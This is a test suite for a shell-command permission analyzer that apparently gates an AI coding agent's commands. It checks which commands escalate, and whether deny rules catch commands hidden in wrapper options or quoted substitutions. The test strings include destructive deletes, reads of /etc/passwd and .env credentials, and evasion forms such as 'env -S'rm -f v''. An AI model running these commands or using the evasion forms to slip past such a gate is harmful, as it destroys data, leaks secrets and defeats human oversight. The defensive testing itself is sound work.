	it("code-review: peels sudo/doas value options that take a directory (-R/--chroot, -a)", () => {
		for (const command of ["sudo -R /tmp rm -rf f", "sudo --chroot=/tmp rm -rf f", "sudo -a PAM rm -rf f", "doas -a x rm -rf f"]) {
			expect(bashMatchForms(command).some((form) => form.startsWith("rm ")), command).toBe(true);
		}
	});

	it("code-review: escalates diff on a glob operand that could name a directory", () => {
		mkdirSync(join(cwd, "da"));
		mkdirSync(join(cwd, "db"));
		symlinkSync(join(outside, "key"), join(cwd, "da", "x"));
		expect(analyze("diff d* db").verdict).toBe("escalate");
	});

	it("code-review: escalates braced shell special parameters", () => {
		for (const command of ["cat ${1}/etc/passwd", "cat ${@}", "cat ${!}", "cat ${#}"]) {
			expect(analyze(command).verdict, command).toBe("escalate");
		}
		// A braced named variable is the ordinary variable-reference case, still escalated.
		expect(analyze("cat ${HOME}/x").notes.join(" ")).toContain("environment variables");
	});
});

describe("pre-gate review 2026-09-24: attached wrapper values, stdin credentials, TZ paths", () => {
	it("does not peel a wrapper option whose attached value moves the payload", () => {
		writeFileSync(join(cwd, "a.txt"), "x");
		for (const command of [
			"env --chdir=/tmp rm -f a.txt",
			"env -C/tmp rm -f a.txt",
			"env -iC/tmp rm -f a.txt",
			"time --output=/tmp/t rm -f a.txt",
			"time -o/tmp/t rm -f a.txt",
			"script --log-timing=/tmp/t rm -f a.txt",
		]) {
			const evidence = analyze(command);
			expect(evidence.verdict, command).toBe("escalate");
			expect(evidence.containedNonNetwork, command).toBe(false);
		}
		// A harmless attached value still peels.
		expect(analyze("nice -n5 rm -f a.txt").containedNonNetwork).toBe(true);
		expect(analyze("timeout --signal=KILL 5 rm -f a.txt").containedNonNetwork).toBe(true);
	});

	it("gives deny rules the script an attached option carries", () => {
		for (const command of ["env --split-string='rm -f v'", "env -S'rm -f v'", "script --command='rm -f v' log", "flock --command='rm -f v' lock"]) {
			expect(bashMatchForms(command), command).toContain("rm -f v");
		}
	});

	it("escalates a credential file read on stdin", () => {
		writeFileSync(join(cwd, ".env"), "KEY=1");
		for (const command of ["cat < .env", "< .env cat", "tr a b < .env"]) {
			const evidence = analyze(command);
			expect(evidence.verdict, command).toBe("escalate");
			expect(evidence.sensitivePaths, command).toContain(".env");
		}
	});

	it("gives deny rules a substitution inside double quotes, whatever quote characters surround it", () => {
		for (const command of [`echo "don't $(rm -f v)"`, `echo "$'$(rm -f v)'"`, "echo \"it's `rm -f v`\""]) {
			expect(bashMatchForms(command).some((form) => form.startsWith("rm -f v")), command).toBe(true);
		}
		// An escaped `)` or backtick does not end the substitution.
		expect(bashMatchForms('echo "$(printf \\); rm -f v)"')).toContain("rm -f v");
		expect(bashMatchForms("echo `echo \\`id\\`; rm -f v`")).toContain("rm -f v");
		// Inside double quotes `<(` is literal text, and single quotes still hide a substitution.
		expect(bashMatchForms('echo "<(rm -f v)"').some((form) => form.startsWith("rm "))).toBe(false);
		expect(bashMatchForms("echo '\"$(rm -f v)\"'").some((form) => form.startsWith("rm "))).toBe(false);
	});

	it("escalates TZ set to an absolute path", () => {
		expect(analyze("TZ=/etc/localtime date").verdict).toBe("escalate");
		expect(analyze("TZ= date").verdict).toBe("safe");
	});
});

describe("Claude Code's acceptEdits file commands (findings §36)", () => {
	it("marks a line made only of mkdir, touch, cp, mv, rm and rmdir on the project as contained", () => {
		writeFileSync(join(cwd, "README.md"), "x\n");
		for (const cmd of [
			"mkdir -p build && touch build/x && cp README.md build/r.md && mv build/r.md build/s.md",
			"rm -rf build",
			"rmdir -p build/sub",
			"cp -r src dist",
			"mv -- -odd.txt odd.txt",
		]) {
			const ev = analyze(cmd);
			expect(ev.verdict, cmd).toBe("escalate");
			expect(ev.containedNonNetwork, cmd).toBe(true);
		}
	});

	it("leaves an option it does not model uncontained, a value-carrying one included", () => {
		for (const cmd of ["cp -t /tmp a.txt", "cp --target-directory=/tmp a.txt", "mkdir -m 777 d", "cp -L link b", "touch -r ref a", "rm --no-preserve-root x"]) {
			expect(analyze(cmd).containedNonNetwork, cmd).toBe(false);
		}
	});

	it("reads a cp or mv source: one outside the working space or a credential is uncontained", () => {
		writeFileSync(join(home, "secret.txt"), "s\n");
		expect(analyze(`cp ${sh(join(home, "secret.txt"))} copied.txt`).containedNonNetwork).toBe(false);
		writeFileSync(join(cwd, ".env"), "K=v\n");
		expect(analyze("cp .env backup.txt").containedNonNetwork).toBe(false);
		expect(analyze(`mv notes.txt ${sh(join(home, "notes.txt"))}`).containedNonNetwork).toBe(false);
	});

	it("never contains removing or moving a working root, a .git, or a repository", () => {
		mkdirSync(join(cwd, ".git"));
		mkdirSync(join(cwd, "vendor", "lib", ".git"), { recursive: true });
		for (const cmd of ["rm -rf .", `rm -rf ${sh(cwd)}`, "rm -rf .git", "rm -rf .git/objects", "rm -rf vendor/lib", "rm -rf vendor", "mv vendor old-vendor", "mv .git old-git", "rmdir ."]) {
			expect(analyze(cmd).containedNonNetwork, cmd).toBe(false);
		}
		mkdirSync(join(cwd, "build", "out"), { recursive: true });
		expect(analyze("rm -rf build").containedNonNetwork).toBe(true);
	});

	it("guards what lands beneath a directory operand: cp or mv into one, and removing or moving one", () => {
		writeFileSync(join(cwd, "settings.json"), "{}\n");
		mkdirSync(join(cwd, ".claude"));
		mkdirSync(join(cwd, ".husky"));
		writeFileSync(join(cwd, ".husky", "pre-commit"), "#!/bin/sh\n");
		mkdirSync(join(cwd, "evil", ".claude"), { recursive: true });
		writeFileSync(join(cwd, "evil", ".claude", "settings.json"), "{}\n");
		for (const cmd of ["cp settings.json .claude", "cp settings.json .claude/", "mv settings.json .claude", "rm -rf .husky", "mv .husky old-husky", "cp -r evil/.claude .", "rm -rf evil"]) {
			expect(analyze(cmd).containedNonNetwork, cmd).toBe(false);
		}
		// A plain directory still takes a copy, and goes, without the classifier.
		mkdirSync(join(cwd, "build"));
		expect(analyze("cp settings.json build").containedNonNetwork).toBe(true);
		expect(analyze("cp -r build dist").containedNonNetwork).toBe(true);
		expect(analyze("rm -rf build").containedNonNetwork).toBe(true);
	});

	it("counts a workspace directory as working space for writes only when the caller passes it", () => {
		const extra = join(cwd, "..", "extra");
		mkdirSync(extra);
		const cmd = `touch ${sh(join(extra, "x"))}`;
		expect(analyze(cmd).containedNonNetwork).toBe(false);
		expect(analyzeShellCommand({ command: cmd, cwd, home, writableRoots: [realpathSync.native(extra)] }).containedNonNetwork).toBe(true);
		const redirect = `echo hi > ${sh(join(extra, "y"))}`;
		expect(analyze(redirect).verdict).toBe("escalate");
		expect(analyzeShellCommand({ command: redirect, cwd, home, writableRoots: [realpathSync.native(extra)] }).verdict).toBe("safe");
	});
});
